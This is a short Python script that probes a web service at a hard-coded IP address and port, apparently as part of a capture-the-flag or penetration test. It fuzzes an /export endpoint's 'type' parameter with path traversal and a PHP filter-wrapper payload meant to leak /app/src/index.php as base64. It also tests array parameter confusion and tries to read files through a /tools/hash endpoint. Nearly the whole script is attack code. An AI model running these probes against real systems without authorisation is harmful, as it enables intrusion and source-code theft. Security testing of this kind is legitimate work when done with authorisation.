# -*- coding: utf-8 -*-
"""Probe /export type dispatch and /tools/hash for error leakage / file read."""
import re, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def show(label, r, n=300):
    t = " ".join(r.text.split())
    print("%-46s %s %s" % (label, r.status_code, t[:n]))


print("=== /export type dispatch")
vals = ["json", "csv", "JSON", "Csv", "json0", "xml", "html", "text", "", "[]", "json[]",
        "..%2Fconfig", "php://filter/convert.base64-encode/resource=/app/src/index.php"]
for v in vals:
    r = S.get(BASE + "/export", params={"type": v}, timeout=20)
    show("type=" + repr(v), r, 220)

print()
print("=== /export type as array")
r = S.get(BASE + "/export?type[]=json&type[]=csv", timeout=20)
show("type[]=json,csv", r, 300)

print()
print("=== /export other params")
for p in ("format", "file", "f", "t", "output", "callback", "class", "engine"):
    r = S.get(BASE + "/export", params={p: "csv"}, timeout=20)
    show("?%s=csv" % p, r, 160)

print()
print("=== /tools/hash")
for algo in ("md5", "sha1", "SHA256", "md5 ", "nope", "", "[]", "sha256,md5"):
    r = S.get(BASE + "/tools/hash", params={"algo": algo, "input": "abc"}, timeout=20)
    show("algo=%r" % algo, r, 200)
r = S.get(BASE + "/tools/hash", params={"input": "abc"}, timeout=20)
show("input only", r, 200)
for k in ("算法", "input", "data", "text", "s", "algo", "algorithm", "hash", "type"):
    r = S.get(BASE + "/tools/hash", params={k: "md5"}, timeout=20)
    show("k=%r=md5" % k, r, 150)

print()
print("=== /tools/hash as path read attempt")
for k in ("算法", "input"):
    r = S.get(BASE + "/tools/hash", params={k: "/app/src/index.php"}, timeout=20)
    show("path in %r" % k, r, 200)
